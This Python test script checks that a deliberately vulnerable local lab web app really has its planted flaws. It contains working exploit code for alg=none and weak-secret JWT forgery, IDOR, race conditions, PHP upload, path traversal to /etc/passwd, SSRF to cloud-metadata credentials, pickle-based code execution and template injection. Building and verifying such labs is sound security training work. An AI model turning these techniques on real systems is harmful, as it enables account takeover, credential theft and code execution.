#!/usr/bin/env python3
"""sx-lab-web 行为断言：确认每个"故意漏洞"真的存在，且没有多余暴露。

用法（容器内）: docker exec sx-lab-web python /lab/verify.py
用法（宿主）  : python verify.py http://127.0.0.1:18080

退出码 0 = 全部符合预期；1 = 有断言失败（并打印哪一条）。
"""
from __future__ import annotations

import concurrent.futures
import json
import sys
import urllib.error
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080").rstrip("/")

results: list[tuple[str, bool, str]] = []


def check(name: str, ok: bool, detail: str = "") -> None:
    results.append((name, ok, detail))
    print(f"[{'PASS' if ok else 'FAIL'}] {name} {detail}")


def req(method: str, path: str, body=None, headers=None, timeout=10):
    url = BASE + path
    data = None
    hdrs = dict(headers or {})
    if body is not None:
        if isinstance(body, (dict, list)):
            data = json.dumps(body).encode()
            hdrs.setdefault("Content-Type", "application/json")
        elif isinstance(body, bytes):
            data = body
        else:
            data = str(body).encode()
    r = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read(), resp.headers
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(), exc.headers


def login(user: str, pwd: str):
    status, raw, headers = req("POST", "/login", {"username": user, "password": pwd})
    sid = None
    for cookie in headers.get_all("Set-Cookie") or []:
        for part in cookie.split(";"):
            k, _, v = part.strip().partition("=")
            if k == "sid":
                sid = v
    return status, sid


def b64u(raw: bytes) -> str:
    import base64
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def forge_none_jwt(claims: dict) -> str:
    header = b64u(b'{"alg":"none","typ":"JWT"}')
    payload = b64u(json.dumps(claims, separators=(",", ":")).encode())
    return f"{header}.{payload}."


def main() -> int:
    # 0) 先重置状态：券/库存/订单/上传会被断言消费，不重置则第二次跑必失败
    req("GET", "/__reset")

    # 1) 健康检查
    status, raw, _ = req("GET", "/healthz")
    check("healthz", status == 200 and b'"ok"' in raw, f"status={status}")

    # 2) 登录
    status, alice_sid = login("alice", "alice123")
    check("login_alice", status == 200 and bool(alice_sid), f"status={status}")
    status, bob_sid = login("bob", "bob123")
    check("login_bob", status == 200 and bool(bob_sid), f"status={status}")
    status, _ = login("alice", "wrong-password")
    check("login_wrong_pwd_rejected", status == 401, f"status={status}")

    if not alice_sid:
        return 1

    # 3) IDOR：alice 能读 bob 的资料
    status, raw, _ = req("GET", "/api/profile?user_id=2", headers={"Cookie": f"sid={alice_sid}"})
    body = raw.decode(errors="replace")
    check("idor_alice_reads_bob", status == 200 and "bob@lab.test" in body,
          f"status={status} body={body[:120]}")

    # 4) 正向对照：自己的资料可读
    status, raw, _ = req("GET", "/api/profile?user_id=1", headers={"Cookie": f"sid={alice_sid}"})
    check("profile_self_readable", status == 200 and "alice@lab.test" in raw.decode(errors="replace"),
          f"status={status}")

    # 5) 未登录不可读（负向对照，防止"全放开"）
    status, _, _ = req("GET", "/api/profile?user_id=1")
    check("profile_requires_login", status == 401, f"status={status}")

    # 6) JWT：拿一个合法低权 token
    status, raw, _ = req("POST", "/api/token", {"username": "alice", "password": "alice123"})
    token = json.loads(raw).get("token") if status == 200 else None
    check("token_issued", bool(token), f"status={status}")
    if token:
        status, raw, _ = req("GET", "/api/me", headers={"Authorization": f"Bearer {token}"})
        check("me_with_valid_token", status == 200 and b'"alice"' in raw, f"status={status}")
        status, _, _ = req("GET", "/api/admin", headers={"Authorization": f"Bearer {token}"})
        check("admin_denied_for_user_token", status == 403, f"status={status}")

    # 7) JWT 伪造：alg=none 提权
    forged = forge_none_jwt({"sub": "attacker", "role": "admin", "uid": 999})
    status, raw, _ = req("GET", "/api/admin", headers={"Authorization": f"Bearer {forged}"})
    check("jwt_alg_none_admin", status == 200 and b"admin_via_forged_jwt" in raw, f"status={status}")

    # 8) JWT 伪造：弱密钥 HS256
    import base64
    import hashlib
    import hmac
    header = b64u(b'{"alg":"HS256","typ":"JWT"}')
    payload = b64u(json.dumps({"sub": "attacker", "role": "admin"}, separators=(",", ":")).encode())
    sig = hmac.new(b"lab-secret-2026", f"{header}.{payload}".encode(), hashlib.sha256).digest()
    weak = f"{header}.{payload}.{b64u(sig)}"
    status, _, _ = req("GET", "/api/admin", headers={"Authorization": f"Bearer {weak}"})
    check("jwt_weak_secret_admin", status == 200, f"status={status}")

    # 9) 优惠券并发重复使用
    with concurrent.futures.ThreadPoolExecutor(max_workers=6) as pool:
        futures = [pool.submit(req, "POST", "/api/coupon/redeem", {"code": "WELCOME10"},
                               {"Cookie": f"sid={alice_sid}"}) for _ in range(6)]
        wins = sum(1 for f in futures if f.result()[0] == 200)
    check("coupon_race_duplicate", wins > 1, f"simultaneous_successes={wins} (预期 >1)")

    # 10) 超卖
    status, raw, _ = req("GET", "/api/stock")
    before = json.loads(raw).get("stock", {}).get("A1", 0) if status == 200 else 0
    if before >= 2:
        n = min(6, before + 2)
        with concurrent.futures.ThreadPoolExecutor(max_workers=n) as pool:
            futures = [pool.submit(req, "POST", "/api/order", {"sku": "A1", "qty": 1},
                                   {"Cookie": f"sid={alice_sid}"}) for _ in range(n)]
            ok = sum(1 for f in futures if f.result()[0] == 200)
        check("oversell_race", ok > before, f"attempts={n} accepted={ok} stock_before={before}")
    else:
        check("oversell_race", False, f"库存不足无法测试 before={before}")

    # 11) 上传 + 回读
    marker = b"<?php echo 'SXLAB_UPLOAD_OK'; ?>"
    status, raw, _ = req("POST", "/upload?name=probe.php", marker,
                         {"Cookie": f"sid={alice_sid}"})
    ok_upload = status == 200
    status2, raw2, _ = req("GET", "/uploads/probe.php")
    check("upload_then_read", ok_upload and status2 == 200 and b"SXLAB_UPLOAD_OK" in raw2,
          f"upload={status} read={status2}")

    # 12) 上传必须登录（负向对照）
    status, _, _ = req("POST", "/upload?name=anon.txt", b"x")
    check("upload_requires_login", status == 401, f"status={status}")

    # 13) LFI：读 /srv/lab-files/secret.txt
    status, raw, _ = req("GET", "/api/download?name=secret.txt",
                         headers={"Cookie": f"sid={alice_sid}"})
    check("lfi_read_secret", status == 200 and b"FAKE-db-pass-9x8" in raw,
          f"status={status} body={raw[:60]!r}")

    # 14) LFI：穿越到 /etc/passwd
    status, raw, _ = req("GET", "/api/download?name=../../etc/passwd",
                         headers={"Cookie": f"sid={alice_sid}"})
    check("lfi_traversal_etc_passwd", status == 200 and b"root:" in raw,
          f"status={status}")

    # 15) 不存在的文件必须 404（负向对照）
    status, _, _ = req("GET", "/api/download?name=nope.txt",
                       headers={"Cookie": f"sid={alice_sid}"})
    check("lfi_missing_404", status == 404, f"status={status}")

    # 16) SSRF -> 假元数据（B 链 3）：服务端代取本机元数据端点
    md_url = "http://127.0.0.1:8080/latest/meta-data/iam/security-credentials/lab-role"
    status, raw, _ = req("GET", "/api/fetch?url=" + urllib.parse.quote(md_url, safe=""),
                         headers={"Cookie": f"sid={alice_sid}"})
    body = raw.decode(errors="replace")
    check("ssrf_to_metadata", status == 200 and "FAKE-AKIA-LAB-0001" in body,
          f"status={status} body={body[:100]}")

    # 17) 元数据端点本身可访问（正向对照，说明 SSRF 拿到的不是幻觉）
    status, raw, _ = req("GET", "/latest/meta-data/iam/security-credentials/lab-role")
    check("metadata_endpoint_direct", status == 200 and b"SecretAccessKey" in raw,
          f"status={status}")

    # 18) SSRF 缺参数 → 400（负向对照）
    status, _, _ = req("GET", "/api/fetch", headers={"Cookie": f"sid={alice_sid}"})
    check("ssrf_requires_url", status == 400, f"status={status}")

    # 19) 反序列化 RCE（B 链 2）：pickle 的 __reduce__ 执行 eval("6*7")
    import base64 as _b64
    import pickle

    class _Eval:
        def __reduce__(self):
            return (eval, ("6*7",))

    payload = _b64.b64encode(pickle.dumps(_Eval()))
    status, raw, _ = req("POST", "/api/deserialize", payload,
                         {"Cookie": f"sid={alice_sid}", "Content-Type": "application/octet-stream"})
    check("deser_executes", status == 200 and b'"result": "42"' in raw.replace(b'"42"', b'"42"'),
          f"status={status} body={raw[:80]}")

    # 20) 反序列化坏数据 → ok=False（负向对照，不能崩）
    status, raw, _ = req("POST", "/api/deserialize", b"not-a-pickle",
                         {"Cookie": f"sid={alice_sid}"})
    check("deser_bad_payload_survives", status == 200 and b'"ok": false' in raw,
          f"status={status}")

    # 21) SSTI fixture（A7-5）：{{7*7}} 求值 49，{{7*6}} 对照 42
    status, raw, _ = req("GET", "/api/render?tpl=" + urllib.parse.quote("{{7*7}}", safe=""))
    check("ssti_fixture_probe", status == 200 and b'"result": 49' in raw, f"status={status}")
    status, raw, _ = req("GET", "/api/render?tpl=" + urllib.parse.quote("{{7*6}}", safe=""))
    check("ssti_fixture_control", status == 200 and b'"result": 42' in raw, f"status={status}")

    # 22) PHP 反序列化 fixture：O: 对象命中，良性字符串不命中
    status, raw, _ = req("POST", "/api/deserialize/php",
                         _b64.b64encode(b'O:12:"SXLabGadget":0:{}'),
                         {"Content-Type": "application/octet-stream"})
    check("deser_php_probe", status == 200 and b"SXLAB_PHP_OBJECT" in raw, f"status={status}")
    status, raw, _ = req("POST", "/api/deserialize/php",
                         _b64.b64encode(b's:14:"benign-control";'),
                         {"Content-Type": "application/octet-stream"})
    check("deser_php_control", status == 200 and b'"ok": false' in raw, f"status={status}")

    # 23) Java 反序列化 fixture：Java 魔数命中，普通字节不命中
    status, raw, _ = req("POST", "/api/deserialize/java",
                         _b64.b64encode(b"\xac\xed\x00\x05SXLAB"),
                         {"Content-Type": "application/octet-stream"})
    check("deser_java_probe", status == 200 and b"SXLAB_JAVA_OBJECT" in raw, f"status={status}")
    status, raw, _ = req("POST", "/api/deserialize/java", _b64.b64encode(b"benign-control"),
                         {"Content-Type": "application/octet-stream"})
    check("deser_java_control", status == 200 and b'"ok": false' in raw, f"status={status}")

    failed = [name for name, ok, _ in results if not ok]
    print(f"\n{len(results) - len(failed)}/{len(results)} passed")
    if failed:
        print("FAILED: " + ", ".join(failed))
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
